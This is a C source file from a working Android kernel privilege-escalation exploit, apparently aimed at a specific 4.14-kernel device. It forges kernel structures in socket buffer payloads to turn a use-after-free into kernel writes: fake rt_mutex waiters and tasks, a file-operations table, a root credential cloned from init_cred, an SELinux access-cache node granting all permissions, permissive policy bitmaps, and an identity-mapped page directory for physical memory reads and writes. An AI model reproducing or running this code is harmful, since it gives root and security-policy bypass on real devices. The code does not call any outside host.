/* SPDX-License-Identifier: AGPL-3.0-only
 * Portions derived from GhostLock-OPPO-PCKM00 (Apache-2.0); see NOTICE. */
#include "common.h"
#include <poll.h>
#include "kernelsnitch/kernelsnitch.h"
#include "init_cred_389.h"

static unsigned char *skb_buf;
static int reclaim_sv[2] = {-1, -1};
/* Extra reclaim sockets (same payload sends) kept at file scope so the
 * placement probe can peek every queue the reclaimed page may live in. */
static int reclaim_rs2[2] = { -1, -1 };
static int reclaim_rs3[2] = { -1, -1 };
static int reclaim_rs4[2] = { -1, -1 };
static int reclaim_ex[8][2];
static int reclaim_ex_init = 0;

uintptr_t page_base;
uintptr_t last_leaked_mm;

ssize_t read_timeout_ms(int fd, void *buf, size_t n, int ms) {
  struct pollfd pfd = { fd, POLLIN, 0 };
  int r = poll(&pfd, 1, ms);
  if (r <= 0) return -1;
  return read(fd, buf, n);
}

void log_meminfo(const char *tag) {
  FILE *f = fopen("/proc/meminfo", "r");
  if (!f) { pr_warning("meminfo %s open failed\n", tag); return; }
  long slab = -1, freek = -1, avail = -1, shmem = -1, anon = -1, pgtbl = -1;
  char line[256];
  while (fgets(line, sizeof(line), f)) {
    long v;
    if (sscanf(line, "Slab: %ld kB", &v) == 1) slab = v;
    else if (sscanf(line, "MemFree: %ld kB", &v) == 1) freek = v;
    else if (sscanf(line, "MemAvailable: %ld kB", &v) == 1) avail = v;
    else if (sscanf(line, "Shmem: %ld kB", &v) == 1) shmem = v;
    else if (sscanf(line, "AnonPages: %ld kB", &v) == 1) anon = v;
    else if (sscanf(line, "PageTables: %ld kB", &v) == 1) pgtbl = v;
  }
  fclose(f);
  pr_info("meminfo %s Slab=%ldkB MemFree=%ldkB MemAvail=%ldkB Shmem=%ld Anon=%ld PgTbl=%ld\n",
          tag, slab, freek, avail, shmem, anon, pgtbl);
}
int g_probe_skip_lock_self;
int ctrl_no_send;
uintptr_t fake_lock;
uintptr_t fake_w0;
uintptr_t fake_task;
uintptr_t fake_parent;
uintptr_t fake_right;
uintptr_t fake_left;
uintptr_t fake_fops;
uintptr_t binwrite_target;
char ashmem_path[256] = "/dev/ashmem";

size_t ks_override_threshold_mult = 0;
size_t ks_override_missing = 0;
size_t ks_override_slab_order = 0;
size_t ks_override_hashsize = 0;
size_t ks_override_stride_a = 0;
size_t ks_override_stride_b = 0;

















__attribute__((weak))


__attribute__((weak))


void read_first_line(const char *path, char *buf, size_t len) {
  if (!len) {
    return;
  }
  snprintf(buf, len, "unreadable");
  int fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    return;
  }
  ssize_t n = read(fd, buf, len - 1);
  int saved_errno = errno;
  close(fd);
  if (n <= 0) {
    errno = saved_errno;
    snprintf(buf, len, "unreadable");
    return;
  }
  buf[n] = 0;
  buf[strcspn(buf, "\r\n")] = 0;
}

void log_startup_context(void) {
  char attr[256];
  char enforce[32];
  char status[4096];
  char limits[160] = "NoNewPrivs=? Seccomp=? Seccomp_filters=?";
  read_first_line("/proc/self/attr/current", attr, sizeof(attr));
  read_first_line("/sys/fs/selinux/enforce", enforce, sizeof(enforce));
  int fd = open("/proc/self/status", O_RDONLY | O_CLOEXEC);
  if (fd >= 0) {
    ssize_t n = read(fd, status, sizeof(status) - 1);
    close(fd);
    if (n > 0) {
      status[n] = 0;
      const char *names[] = {"NoNewPrivs:", "Seccomp:", "Seccomp_filters:"};
      char values[3][32] = {"?", "?", "?"};
      for (size_t i = 0; i < 3; i++) {
        char *p = strstr(status, names[i]);
        if (p) {
          p += strlen(names[i]);
          while (*p == '\t' || *p == ' ') {
            p++;
          }
          size_t len = strcspn(p, "\r\n");
          if (len >= sizeof(values[i])) {
            len = sizeof(values[i]) - 1;
          }
          memcpy(values[i], p, len);
          values[i][len] = 0;
        }
      }
      snprintf(limits, sizeof(limits), "NoNewPrivs=%s Seccomp=%s "
               "Seccomp_filters=%s", values[0], values[1], values[2]);
    }
  }
  pr_success("startup context pid=%d uid=%u euid=%u gid=%u egid=%u attr=%s enforce=%s\n",
             getpid(), getuid(), geteuid(), getgid(), getegid(), attr,
             enforce);
  pr_success("startup limits pid=%d %s\n", getpid(), limits);
  pr_success("build config pid=%d label=%s slide=pselect main=pselect\n",
             getpid(), BUILD_VARIANT_LABEL);
  pr_success("p0 profile pid=%d phys_offset=%016llx kernel_phys_load=%016llx "
             "delta=%016llx slide_logger=%016llx bootid_data=%016llx "
             "init_task=%016llx root_tg=%016llx sysctl_bootid=%016llx\n",
             getpid(), (unsigned long long)P0_PHYS_OFFSET,
             (unsigned long long)P0_KERNEL_PHYS_LOAD,
             (unsigned long long)P0_KERNEL_PHYS_DELTA,
             (unsigned long long)SLIDE_NFULNL_LOGGER,
             (unsigned long long)SLIDE_RANDOM_BOOT_ID_DATA,
             (unsigned long long)SLIDE_INIT_TASK,
             (unsigned long long)SLIDE_ROOT_TASK_GROUP,
             (unsigned long long)SLIDE_SYSCTL_BOOTID);
}



void disable_rseq_for_thread(void) {
  return;
}

long futex_op(uint32_t *uaddr, int op, uint32_t val,
              const struct timespec *timeout, uint32_t *uaddr2,
              uint32_t val3) {
  return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val3);
}

long sched_setattr_tid(int tid, int nice_value) {
  struct local_sched_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.size = sizeof(attr);
  attr.sched_policy = SCHED_BATCH;
  attr.sched_nice = nice_value;
  return syscall(SYS_sched_setattr, tid, &attr, 0);
}











/* Runtime linear map: __phys_to_virt(x) = (x - memstart_addr) | 0xffffffc000000000,
 * proven from arm64_memblock_init in vmlinux_389.elf. memstart_addr is KASLR
 * randomized (1 GiB aligned); the compile-time PAGE_OFFSET/PHYS_OFFSET form is
 * only a pre-leak fallback (safe for the SLIDE write chain, proven Gate 6b). */
static uint64_t g_y75_memstart_addr;
static int g_y75_memstart_known;

void y75_set_memstart_addr(uint64_t addr) {
  if ((addr & 0x3fffffffULL) != 0 || (addr >> 56) != 0xff) {
    pr_warning("memstart: refusing invalid value %016llx\n",
               (unsigned long long)addr);
    return;
  }
  g_y75_memstart_addr = addr;
  g_y75_memstart_known = 1;
  pr_success("memstart: runtime memstart_addr=%016llx\n",
             (unsigned long long)addr);
}

uint64_t y75_get_memstart_addr(void) { return g_y75_memstart_addr; }

int y75_memstart_known(void) { return g_y75_memstart_known; }

uintptr_t p0_data_alias(uintptr_t image_addr) {
  uintptr_t off = image_addr - KIMAGE_TEXT_BASE;
  uint64_t phys = P0_KERNEL_PHYS_LOAD + off;
  if (g_y75_memstart_known) {
    return (uintptr_t)(((phys - g_y75_memstart_addr) | 0xffffffc000000000ULL));
  }
  return ((phys - P0_PHYS_OFFSET) | P0_PAGE_OFFSET);
}



uintptr_t data_addr(uintptr_t image_addr) {
  return p0_data_alias(image_addr);
}

uintptr_t kaslr_image_addr(uintptr_t image_addr) {
  if (!kaslr_done) {
    return image_addr;
  }
  return kaslr_base + (image_addr - KIMAGE_TEXT_BASE);
}

uintptr_t text_addr(uintptr_t image_addr) {
  return kaslr_image_addr(image_addr);
}





void put64(unsigned char *p, size_t off, uint64_t value) {
  memcpy(p + off, &value, sizeof(value));
}

void put32(unsigned char *p, size_t off, uint32_t value) {
  memcpy(p + off, &value, sizeof(value));
}

uintptr_t fops_table_slide = 0;

static uintptr_t fops_addr(uintptr_t image_addr) {
  return image_addr + fops_table_slide;
}

void put_fake_fops_table(unsigned char *p, size_t off) {
  put64(p, off + FOPS_OWNER_OFF, 0);
  put64(p, off + FOPS_LLSEEK_OFF,
        fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
  /* 4.14: configfs has NO read_iter/write_iter; VFS falls back to
   * f_op->read / f_op->write. Point those at the bin_file handlers and
   * keep the iter slots NULL so pwrite()/pread() hit configfs. */
  put64(p, off + FOPS_READ_ITER_OFF, 0);
  put64(p, off + FOPS_WRITE_ITER_OFF, 0);
  put64(p, off + FOPS_READ_OFF, fops_addr(CONFIGFS_READ_BIN_FILE));
  put64(p, off + FOPS_WRITE_OFF, fops_addr(CONFIGFS_WRITE_BIN_FILE));
  put64(p, off + FOPS_IOCTL_OFF, fops_addr(ASHMEM_IOCTL));
  put64(p, off + FOPS_COMPAT_IOCTL_OFF, fops_addr(ASHMEM_COMPAT_IOCTL));
  put64(p, off + FOPS_MMAP_OFF, fops_addr(ASHMEM_MMAP));
  put64(p, off + FOPS_OPEN_OFF, fops_addr(ASHMEM_OPEN));
  put64(p, off + FOPS_RELEASE_OFF, fops_addr(ASHMEM_RELEASE));
  put64(p, off + FOPS_SPLICE_READ_OFF, fops_addr(GENERIC_FILE_SPLICE_READ));
  put64(p, off + FOPS_SHOW_FDINFO_OFF, 0);
}







pid_t clone_child(void) {
  pid_t child = SYSCHK(syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0));
  if (child == 0) {
    SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
    if (getppid() == 1) {
      _exit(0);
    }
    pin_to_core(CORE);
    for (;;) {
      pause();
    }
  }
  return child;
}



int open_memfd(pid_t child) {
  char path[64];
  snprintf(path, sizeof(path), "/proc/%d/mem", child);
  return SYSCHK(open(path, O_RDONLY));
}

















static int payload_is_slide(int mode) {
  return mode == PAGE_PAYLOAD_SLIDE || mode == PAGE_PAYLOAD_SLIDE_FOPS ||
         mode == PAGE_PAYLOAD_EMPTY_PGD || mode == PAGE_PAYLOAD_CRED ||
         mode == PAGE_PAYLOAD_PERM || mode == PAGE_PAYLOAD_AVC;
}

/* Runtime tuple for the fake AVC node (set by avc1_run before prepare). */
uint32_t avc_fake_ssid = 0;
uint32_t avc_fake_tsid = 0;
uint32_t avc_fake_tclass = 0;

/* Fake avc_node for one tuple: ae {ssid,tsid,tclass,avd}, list at +0x28.
 * avd.allowed = ~0 grants every permission in the class; auditdeny = ~0 keeps
 * audit behaviour for unrequested perms; flags = 0 (not permissive, just
 * allowed). The chain writes slots[hash].first = &node->list and clobbers
 * node->list.pprev, which hlist lookups never read. */
static void put_fake_avc_node(unsigned char *p) {
  size_t o = AVC_NODE_OFF;
  memset(p + o, 0, 0x50);
  put32(p, o + 0x00, avc_fake_ssid);
  put32(p, o + 0x04, avc_fake_tsid);
  put32(p, o + 0x08, avc_fake_tclass);
  put32(p, o + 0x0c, 0xffffffffu);   /* avd.allowed */
  put32(p, o + 0x10, 0);             /* avd.auditallow */
  put32(p, o + 0x14, 0xffffffffu);   /* avd.auditdeny */
  put32(p, o + 0x18, 0);             /* avd.seqno */
  put32(p, o + 0x1c, 0);             /* avd.flags */
  /* list.next (+0x28) = 0, list.pprev (+0x30) = 0 */
}

/* Fake cred for the page-cred escalation: copy the ELF init_cred image,
 * make usage non-zero-forever, point security at the in-page blob, and
 * apply the four image relocations with the KASLR slide. Offsets from
 * cap_capable (euid 0x14, cap_effective 0x38, user_ns 0x88) and init_cred
 * relocations (user 0x80, user_ns 0x88, group_info 0x90, extra 0x98).
 * The same page may hold skb payload starting at offset 0 (kmalloc-4k head),
 * 0xEC0 (first order3 frag), 0x8EC0 or 0x9000 (second skb frag); copy both
 * objects to every mapped offset so base+FAKE_CRED_OFF is always valid. */
static void put_fake_cred(unsigned char *p, uintptr_t base) {
  static const size_t map_off[] = { 0, 0xEC0, 0x8EC0, 0x9000 };
  _Static_assert(FAKE_CRED_OFF + 0xB0 <= FAKE_SEC_OFF, "cred/security overlap");
  _Static_assert(FAKE_SEC_OFF + 0x40 <= 0xEC0, "security outside skb head");
  for (size_t mi = 0; mi < sizeof(map_off) / sizeof(map_off[0]); mi++) {
    size_t d = map_off[mi];
    size_t co = d + FAKE_CRED_OFF;
    size_t so = d + FAKE_SEC_OFF;
    if (co + sizeof(y75_init_cred_image) > SKB_SEND_SIZE ||
        so + 0x40 > SKB_SEND_SIZE)
      continue;
    memcpy(p + co, y75_init_cred_image, sizeof(y75_init_cred_image));
    put32(p, co + 0x00, 0x7ffffff0u);                 /* usage: never freed */
    put64(p, co + 0x78, base + FAKE_SEC_OFF);         /* security blob */
    put64(p, co + 0x80, text_addr(KIMAGE_TEXT_BASE + INIT_USER_OFF));
    put64(p, co + 0x88, text_addr(KIMAGE_TEXT_BASE + INIT_USER_NS_OFF));
    put64(p, co + 0x90, text_addr(KIMAGE_TEXT_BASE + INIT_GROUPS_OFF));
    put64(p, co + 0x98, text_addr(KIMAGE_TEXT_BASE + INIT_CRED_P98_OFF));
    memset(p + so, 0, 0x40);
    put32(p, so + 0x00, 1);                           /* task_security_struct.osid */
    put32(p, so + 0x04, 1);                           /* task_security_struct.sid */
  }
}

static uint64_t pget64(const unsigned char *p, size_t off) {
  uint64_t v;
  memcpy(&v, p + off, 8);
  return v;
}

/* Y75_CONTAINMENT_CHECK=1: every pointer the PI walk can dereference from the
 * fake structures must point inside our payload page or at a legitimate
 * kernel object the chain intentionally uses. */
static int containment_check(const unsigned char *p, uintptr_t base) {
  uintptr_t lo = base, hi = base + SKB_SEND_SIZE;
  uintptr_t allow[8];
  int na = 0;
  allow[na++] = text_addr(INIT_TASK);
  allow[na++] = SLIDE_INIT_TASK;
  allow[na++] = text_addr(ROOT_TASK_GROUP);
  allow[na++] = SLIDE_ROOT_TASK_GROUP;
  allow[na++] = text_addr(FAIR_SCHED_CLASS);
  allow[na++] = data_addr(ASHMEM_MISC_FOPS);
  allow[na++] = text_addr(KIMAGE_TEXT_BASE + INIT_CRED_OFF);
  static const struct { size_t off; const char *name; } fld[] = {
    { LOCK_OFF + 0x10, "lock.leftmost" },
    { LOCK_OFF + 0x18, "lock.owner" },
    { LOCK_OFF + 0x38, "lock.self" },
    { W0_OFF + 0x00, "w0.tree" },
    { W0_OFF + 0x08, "w0.tree.r" },
    { W0_OFF + 0x10, "w0.tree.l" },
    { W0_OFF + FAKE_WAITER_TASK_OFF, "w0.task" },
    { W0_OFF + FAKE_WAITER_LOCK_OFF, "w0.lock" },
    { W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF, "w0.pi" },
    { W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 8, "w0.pi.r" },
    { W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, "w0.pi.l" },
    { FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF, "task.pi_w" },
    { FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 8, "task.pi_w.l" },
    { FAKE_TASK_OFF + FAKE_TASK_TASK_GROUP_OFF, "task.tg" },
    { FAKE_TASK_OFF + FAKE_TASK_PI_TOP_TASK_OFF, "task.top" },
    { FAKE_TASK_OFF + FAKE_TASK_PI_BLOCKED_ON_OFF, "task.blocked" },
    { FAKE_TASK_OFF + FAKE_TASK_SCHED_CLASS_OFF, "task.sclass" },
    { FAKE_TASK_OFF + FAKE_TASK_CRED_OFF, "task.cred" },
    { FAKE_TASK_OFF + FAKE_TASK_REAL_CRED_OFF, "task.rcred" },
  };
  int bad = 0;
  for (size_t i = 0; i < sizeof(fld)/sizeof(fld[0]); i++) {
    uintptr_t v = (uintptr_t)pget64(p, fld[i].off) & ~3ULL;
    if (!v) continue;
    int ok = (v >= lo && v < hi);
    for (int a = 0; a < na && !ok; a++) if (v == (allow[a] & ~3ULL)) ok = 1;
    if (!ok) {
      pr_error("containment: %s=%016zx outside page/allowlist\n",
               fld[i].name, (size_t)v);
      bad++;
    }
  }
  return bad == 0;
}

int prepare_skb_payload(uintptr_t base, int payload_mode) {
  memset(skb_buf, 0, SKB_SEND_SIZE);

  uintptr_t payload_base = base + SKB_DATA_DELTA;

  fake_lock = payload_base + LOCK_OFF;
  fake_w0 = payload_base + W0_OFF;
  fake_task = payload_base + FAKE_TASK_OFF;
  fake_fops = payload_base + FOPS_TABLE_OFF;
  if (payload_mode == PAGE_PAYLOAD_FOPS) {
    fake_parent = fake_fops;
    fake_right = data_addr(ASHMEM_MISC_FOPS);
    fake_left = 0;
    binwrite_target = payload_base + SCRATCH_OFF;
  } else {
    fake_parent = data_addr(ASHMEM_MISC_FOPS) - 8;
    fake_right = fake_fops;
    fake_left = payload_base + LEFT_OFF;
    binwrite_target = payload_base + FOPS_OFF + 0x700;
  }

  uintptr_t write_pc = fake_fops;
  uintptr_t write_right = data_addr(ASHMEM_MISC_FOPS);
  uintptr_t write_left = 0;
  uint64_t waiter_task = text_addr(INIT_TASK);
  uint64_t task_group = text_addr(ROOT_TASK_GROUP);
  uint64_t pi_top_task = text_addr(INIT_TASK);
  if (payload_is_slide(payload_mode)) {
    write_pc = 0;
    write_right = 0;
    write_left = 0;
    waiter_task = SLIDE_INIT_TASK;
    task_group = SLIDE_ROOT_TASK_GROUP;
    pi_top_task = SLIDE_INIT_TASK;
  }

  /* PD2156：reclaim 页可能是 skb1 的 frag（payload↔页偏移差 0xEC0）或 skb2 的
   * frag（差 0x9000）。两种映射下，同一绝对地址对应的 payload 偏移相差
   * 0x9000-0xEC0 = 0x8140。因此把布局复制到 +0x8140，双映射兼容。 */
  static const size_t payload_bases[] = { 0, ORDER3_SIZE, 0x8140 };
  for (size_t bi = 0; bi < sizeof(payload_bases)/sizeof(payload_bases[0]); ++bi) {
    unsigned char *p = skb_buf + payload_bases[bi] + SKB_FRAG_BIAS;

    /* PD2156: 4.14 结构体区域先清零（页填充为 0x41，未初始化字段会被误读） */
    memset(p + LOCK_OFF, 0, 0x20);
    memset(p + W0_OFF, 0, 0x60);
    memset(p + FAKE_TASK_OFF, 0, 0xba8);
    put32(p, LOCK_OFF + 0x00, 0);
    if (payload_is_slide(payload_mode)) {
      /* 让 rt_mutex_top_waiter() 返回 fake_lock 自身：leftmost=fake_lock，
       * 并把 fake_lock+0x38（rt_mutex_waiter.lock 字段）回指 fake_lock，
       * 以满足 BUG_ON(w->lock != lock)。owner=0 使链条在 dequeue/enqueue
       * 写完成后立即结束。 */
      put64(p, LOCK_OFF + 0x08, 0);
      if (!g_probe_skip_lock_self) {
        put64(p, LOCK_OFF + 0x10, fake_lock);
        put64(p, LOCK_OFF + 0x38, fake_lock);
      }
      put64(p, LOCK_OFF + 0x18, 0);
    } else {
      put64(p, LOCK_OFF + 0x08, fake_w0);
      put64(p, LOCK_OFF + 0x10, fake_w0);
      put64(p, LOCK_OFF + 0x18, fake_task | 1);
    }

    put64(p, W0_OFF + 0x00, 1);
    put64(p, W0_OFF + 0x08, 0);
    put64(p, W0_OFF + 0x10, 0);
    put32(p, W0_OFF + FAKE_WAITER_TREE_PRIO_OFF, FAKE_WAITER_PRIO);
    put64(p, W0_OFF + FAKE_WAITER_TREE_DEADLINE_OFF, 0);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x00, write_pc);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, write_right);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, write_left);
    put32(p, W0_OFF + FAKE_WAITER_PI_TREE_PRIO_OFF, FAKE_WAITER_PRIO);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_DEADLINE_OFF, 0);
    put64(p, W0_OFF + FAKE_WAITER_TASK_OFF, waiter_task);
    put64(p, W0_OFF + FAKE_WAITER_LOCK_OFF, fake_lock);
#ifndef Y75_RO
    /* write-stage only; kept in source per plan (Y75 38.21.9: fields not present in rt_mutex_waiter, see offsets_389.json frame proof) */
    put32(p, W0_OFF + FAKE_WAITER_WAKE_STATE_OFF, 0);
    put64(p, W0_OFF + FAKE_WAITER_WW_CTX_OFF, 0);
#endif

    put32(p, FAKE_TASK_OFF + FAKE_TASK_USAGE_OFF, 0x100);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_PRIO_OFF, FAKE_TASK_PRIO);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_NORMAL_PRIO_OFF, FAKE_TASK_PRIO);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_PI_LOCK_OFF, 0);
    if (payload_mode == PAGE_PAYLOAD_FOPS) {
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF, 0);
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08, 0);
    } else {
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF,
            fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08,
            fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
    }
    put64(p, FAKE_TASK_OFF + FAKE_TASK_TASK_GROUP_OFF, task_group);
    put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_TOP_TASK_OFF, pi_top_task);
    put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_BLOCKED_ON_OFF, 0);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_STATE_OFF, FAKE_TASK_STATE);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_ON_RQ_OFF, 0);
    put64(p, FAKE_TASK_OFF + FAKE_TASK_SCHED_CLASS_OFF,
          text_addr(FAIR_SCHED_CLASS));

    put64(p, RIGHT_OFF + 0x00, fake_parent);
    put64(p, RIGHT_OFF + 0x08, 0);
    put64(p, RIGHT_OFF + 0x10, 0);

    put64(p, LEFT_OFF + 0x00, fake_parent);
    put64(p, LEFT_OFF + 0x08, 0);
    put64(p, LEFT_OFF + 0x10, 0);

    if (payload_mode == PAGE_PAYLOAD_FOPS) {
      put_fake_fops_table(p, FOPS_TABLE_OFF);
    } else {
      /* MAPTEST：若该页确实载有 payload，则在若干可能映射 S 下，
       * page+0 处都可读出可用的 fake rt_mutex（leftmost=self=base，
       * (base+0x38)=base 通过 rt_mutex_top_waiter 的 BUG_ON）。
       * 用于 mapwrite 探针：链写 page+0x800 后从 skb recv 里搜索标记。 */
      static const size_t maptest_off[] = { 0x0, 0x1000, 0x2000, 0x3000,
                                            0x4000, 0x5000, 0x6000, 0x7000,
                                            0xEC0, 0x9000 };
      for (size_t mi = 0; mi < sizeof(maptest_off)/sizeof(maptest_off[0]); mi++) {
        size_t P = maptest_off[mi];
        /* 防止越界写（skb_buf 大小为 SKB_SEND_SIZE）：副本可能超出缓冲。 */
        size_t abs_off = (size_t)((p - skb_buf) + P);
        if (abs_off + 0x40 > SKB_SEND_SIZE) continue;
        /* 绝不能用 maptest 覆盖 fake PGD：a fault handler treats a non-zero
         * entry as a table pointer, so a probe value here oopses the kernel. */
        size_t pgd_abs = (size_t)((p - skb_buf) + PGD_PAYLOAD_OFF);
        if (abs_off < pgd_abs + 4096 && abs_off + 0x40 > pgd_abs) continue;
        put32(p, P + 0x00, 0);
        put64(p, P + 0x08, 0);
        put64(p, P + 0x10, base);
        put64(p, P + 0x18, 0);
        put64(p, P + 0x38, base);
      }
    }
    if (payload_mode == PAGE_PAYLOAD_FOPS) {
      put_fake_fops_table(p, FOPS_TABLE_OFF);
    } else {
      /* fake PGD：512 条 1GB block 描述符，恒等映射 VA == phys
       * （VA pi*1GB -> phys pi*1GB），内核态 copy_{to,from}_user 即可直接
       * 读写任意物理内存（agent 的 buffer VA 就取物理地址）。 */
      /* fake PGD：512 条 1GB block 恒等映射（VA phys -> phys）。 */
      /* 只映射 block 1（VA/phys 1GB..2GB 恒等）：本机所有写目标
       * （capable 头 0x41d01f90、selinux 0x41d02af8、ashmem fops 0x42691710）
       * 都在 phys 1-2GB。其余 511 项保持 0 后，后台 rmap 遍历 agent 的真实用户
       * 映射（高 VA）会看到 pgd 项为 0 并安全返回，不再因 fake 页表崩溃。 */
      if (payload_mode == PAGE_PAYLOAD_EMPTY_PGD) {
        /* All entries none. A none entry is handled by every kernel walk
         * (fault handler allocates a real table, rmap returns early), so the
         * hijacked mm stops being a landmine once it is converted to this. */
        for (size_t pi = 0; pi < 512; pi++) {
          size_t off = PGD_PAYLOAD_OFF + pi * 8;
          if ((size_t)((p - skb_buf) + off) + 8 <= SKB_SEND_SIZE)
            put64(p, off, 0);
        }
      } else {
        /* Entry 1 of the fake PGD is read at skb_buf offset
         * PGD_PAGE_KERNEL_OFF + 8 + D, where D is the skb mapping offset of
         * the reclaimed page. D is unknown at prepare time, so write the
         * identity block descriptor at every candidate D (same set as the
         * maptest copies). Extra copies land at PGD indices outside [0,512)
         * for the other hypotheses, and the agent never touches any other
         * VA after the copy (it stays in the kernel), so they cannot shadow
         * the agent. */
        static const size_t cand_p[] = { 0x0, 0x1000, 0x2000, 0x3000, 0x4000,
                                         0x5000, 0x6000, 0x7000, 0xEC0, 0x9000 };
        static const size_t cand_b[] = { 0, ORDER3_SIZE, 0x8140 };
        uintptr_t self_off = (uintptr_t)(p - skb_buf);
        for (size_t bi = 0; bi < sizeof(cand_b)/sizeof(cand_b[0]); bi++) {
          for (size_t ci = 0; ci < sizeof(cand_p)/sizeof(cand_p[0]); ci++) {
            size_t D = cand_b[bi] + cand_p[ci];
            size_t want = PGD_PAGE_KERNEL_OFF + 8 + D;
            if (want < self_off) continue;
            size_t off = want - self_off;
            if (self_off + off + 8 > SKB_SEND_SIZE) continue;
            put64(p, off, (1ULL << 30) | PGD_IDENT_FLAGS);
          }
        }
      }
    }
    if (payload_mode == PAGE_PAYLOAD_PERM) {
      /* Chained fake ebitmap_nodes. Default: maps all ones, so every type
       * < 6144 reads as permissive. Y75_PERM_TARGETED=1: only the types we
       * need are permissive (kernel=816, shell=1406, untrusted_app=1438;
       * ids resolved from this device's own policy with libsepol), keeping
       * the rest of the system enforcing. The absolute next pointers are
       * valid under BOTH known skb mappings: mapping B shifts page content
       * by 0x8140 and the payload is duplicated at +0x8140, so node k+1 is
       * found at the same address either way. */
      static const uint32_t target_types[] = { 816, 1406, 1438, 1441 };
      int targeted = 0;
      { const char *tv = getenv("Y75_PERM_TARGETED");
        if (tv && tv[0] == '1') targeted = 1; }
      size_t o = PERM_NODE_OFF;
      memset(p + o, 0, 0x40 * PERM_NODES);
      for (int k = 0; k < PERM_NODES; k++) {
        size_t no = o + (size_t)k * 0x40;
        if (k + 1 < PERM_NODES)
          put64(p, no + 0x00, (uint64_t)(payload_base + PERM_NODE_OFF + (size_t)(k + 1) * 0x40));
        if (!targeted) {
          for (int j = 0; j < 6; j++) put64(p, no + 0x08 + (size_t)j * 8, ~0ULL);
        } else {
          uint64_t maps[6] = {0};
          for (size_t ti = 0; ti < sizeof(target_types)/sizeof(target_types[0]); ti++) {
            uint32_t t = target_types[ti];
            if (t < (uint32_t)(k * 384) || t >= (uint32_t)((k + 1) * 384)) continue;
            uint32_t bit = t - (uint32_t)(k * 384);
            maps[bit / 64] |= 1ULL << (bit % 64);
          }
          for (int j = 0; j < 6; j++) put64(p, no + 0x08 + (size_t)j * 8, maps[j]);
        }
        put32(p, no + 0x38, (uint32_t)(k * 384));
      }
    }
    if (payload_mode == PAGE_PAYLOAD_AVC) {
      put_fake_avc_node(p);
    }
    /* SLIDE_FOPS：额外嵌入 fake fops 表（偏移 0x140 起，与 maptest/PGD 不重叠） */
    if (payload_mode == PAGE_PAYLOAD_SLIDE_FOPS) {
      put_fake_fops_table(p, FOPS_TABLE_OFF);
    }
  }
  if (payload_mode == PAGE_PAYLOAD_CRED) {
    put_fake_cred(skb_buf, base);
  }
  {
    const char *cv = getenv("Y75_CONTAINMENT_CHECK");
    if (cv && cv[0] == '1' && payload_mode != PAGE_PAYLOAD_EMPTY_PGD) {
      if (!containment_check(skb_buf, base)) return 0;
    }
  }
  return 1;
}

/* PD2156/4.14.186：mm cache SLUB order=3、对象步长 0x380、futex hashsize=2048。
 * 这些必须作为 KernelSnitch 默认参数，否则扫描几何错误会漏掉真实 mm。 */
static void ks_set_pd2156_defaults(void) {
  ks_override_hashsize = 2048;
  ks_override_stride_a = 0x380;
  ks_override_stride_b = 0x380;
  ks_override_slab_order = 3;
  ks_override_missing = 0;
  ks_override_threshold_mult = 0;
}



/* ===== 物理读 agent =====
 * 子进程先跑 KernelSnitch 碰撞测量（父进程 bruteforce 得到其存活 mm），
 * 随后阻塞在 pipe_write 内核路径上（pipe 已满，尚未拷贝任何数据）。
 * 父进程用 UAF 写原语把 agent->mm->pgd 改成 fake PGD（恒等物理映射）。
 * 父进程再 drain pipe 唤醒 agent：agent 在内核态经 fake 页表从物理地址
 * （buffer VA == phys）拷贝数据进 pipe，然后再次阻塞（永不返回用户态）。 */
uintptr_t agent_phys_target = 0x40080000;



/* 写 agent：子进程负责把父进程送来的数据写入物理地址 agent_phys_target。
 * 用 socketpair + recv(MSG_WAITALL, count=巨大)：拷贝收到的数据后仍在内核中
 * 等待剩余字节（永不返回用户态，避免 mm 销毁触发 pgd_free 释放 fake 页）。
 * 父进程保存 sock_out（发送端），数据会按顺序写到 phys target 起。 */
static int wsock_pair[2] = { -1, -1 };
static int wsock_pair2[2] = { -1, -1 };





/* 受控跨缓存页回收：
 * 依次创建 N=72 个 pause 子进程（索引 35 的进程负责 KernelSnitch 碰撞测量，
 * 其 mm 一定位于“整页都是我们对象”的 SLUB slab 页——无论当前 partial slab
 * 还剩 r(0..36) 个空位，第 36 个分配对象都落在新开的空 slab 里）。
 * 用 /proc/<pid>/mem 打开 pin 住各 mm；泄漏目标进程 mm 地址后全部 kill，
 * 最后关闭目标 mm 的 memfd，使其所在页最后退回 buddy，然后立即 sendmsg 回收。 */
#define CTRL_CHILDREN 432
#define CTRL_VICTIM_IDX 216

static struct kernelsnitch_shared_state *ctrl_ks;
static int ctrl_sync[2];

static pid_t clone_ctrl_ks_child(void) {
  pid_t child = SYSCHK(syscall(SYS_clone, SIGCHLD, NULL, NULL, NULL, 0));
  if (child == 0) {
    SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
    if (getppid() == 1) _exit(0);
    pin_to_core(CORE);
